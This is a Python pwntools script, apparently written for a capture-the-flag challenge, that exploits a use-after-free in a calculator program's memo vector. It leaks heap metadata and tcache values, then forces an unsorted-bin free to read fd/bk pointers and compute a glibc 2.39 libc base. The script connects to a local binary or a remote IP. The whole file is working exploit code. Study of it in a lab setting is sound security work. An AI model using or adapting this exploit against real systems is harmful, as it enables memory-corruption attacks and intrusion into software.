#!/usr/bin/env python3
"""Test script to verify UAF leaks"""
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

def conn():
    if args.REMOTE:
        return remote('34.162.229.67', 5000)
    else:
        return process('./calc/chall')

def send_expr(p, expr):
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(expr.encode() if isinstance(expr, str) else expr)
    line = p.recvline()
    if b'Result = ' in line:
        result = line.split(b'Result = ')[1].strip()
        try:
            return int(result.decode())
        except:
            return result.decode()
    elif b'Error:' in line:
        return None
    return None

def to_unsigned_128(val):
    if val < 0:
        return val + (1 << 128)
    return val

def main():
    p = conn()

    log.info("=== Phase 1: Heap leak via UAF ===")

    # Add "3" at index 0
    send_expr(p, "3")
    log.info("Added '3' at index 0")

    # Trigger UAF: "1+2+3" causes reallocation while holding ref to "3"
    r = send_expr(p, "1+2+3")
    log.info(f"Result of '1+2+3': {r}")

    heap_base = 0
    if r != 6:
        leaked = to_unsigned_128(r - 3)
        log.success(f"Heap metadata leaked: {hex(leaked)}")

        low_64 = leaked & ((1 << 64) - 1)
        high_64 = (leaked >> 64) & ((1 << 64) - 1)

        log.info(f"  Low 64 bits (mangled next): {hex(low_64)}")
        log.info(f"  High 64 bits (tcache key): {hex(high_64)}")

        if low_64 != 0 and low_64 < (1 << 40):
            heap_base = low_64 << 12
            log.success(f"  Heap base: {hex(heap_base)}")

    log.info("\n=== Phase 2: Libc leak via unsorted bin ===")

    # Reset and try to get unsorted bin chunk
    send_expr(p, "reset")

    # Strategy: Grow vector to cap=64, then next realloc frees 64*16=1024 bytes
    # 1024 bytes = 0x400 - this goes to tcache (too small for unsorted)
    # Need 0x420+ for unsorted bin
    # cap=128 gives 128*16=2048=0x800 which goes to unsorted bin!

    # Fill vector to capacity 64
    log.info("Growing vector to trigger large allocation...")
    for i in range(1, 65):
        send_expr(p, str(i))

    # Now size=64, cap=64
    # Need one more to trigger realloc to cap=128
    # When this happens, old 64*16=1024 byte chunk is freed
    # Still tcache size :(

    # Let's try a different approach - fill to 128, then trigger
    send_expr(p, "reset")

    log.info("Growing vector to cap=128...")
    for i in range(1, 129):
        r = send_expr(p, str(i))
        if i % 32 == 0:
            log.info(f"  Added {i} entries...")

    # Now size=128, cap=128
    # Next realloc will free 128*16=2048=0x800 bytes - goes to unsorted bin!

    # We need a value that exists (to get reference) and then add new values
    # to trigger realloc
    send_expr(p, "reset")

    # Add initial value
    send_expr(p, "99")  # index 0

    # Fill to near capacity
    for i in range(1, 128):
        send_expr(p, str(100 + i))

    # Now size=128, cap=128
    # "77+99" will:
    # 1. getMemo("77+99") -> new, triggers realloc cap 128->256, frees 2048 byte chunk!
    # 2. evalAtom: getMemo("99") returns 0, ref = dangling (points to freed unsorted chunk)
    # 3. getMemo("77") -> index 129
    # 4. *ref reads unsorted bin fd/bk pointers!

    log.info("Triggering unsorted bin leak with '77+99'...")
    r = send_expr(p, "77+99")
    log.info(f"Result of '77+99': {r}")

    if r is not None and r != 176:  # 77+99=176
        leaked = to_unsigned_128(r - 77)
        log.success(f"Unsorted bin metadata: {hex(leaked)}")

        low_64 = leaked & ((1 << 64) - 1)
        high_64 = (leaked >> 64) & ((1 << 64) - 1)

        log.info(f"  Low 64 (fd): {hex(low_64)}")
        log.info(f"  High 64 (bk): {hex(high_64)}")

        # Check if this looks like libc
        if low_64 > 0x7f0000000000:
            log.success(f"  Looks like libc pointer!")
            # main_arena offset in glibc 2.39 is around 0x21ace0
            libc_base = low_64 - 0x21ace0
            log.info(f"  Potential libc base: {hex(libc_base)}")

    p.close()

if __name__ == '__main__':
    main()
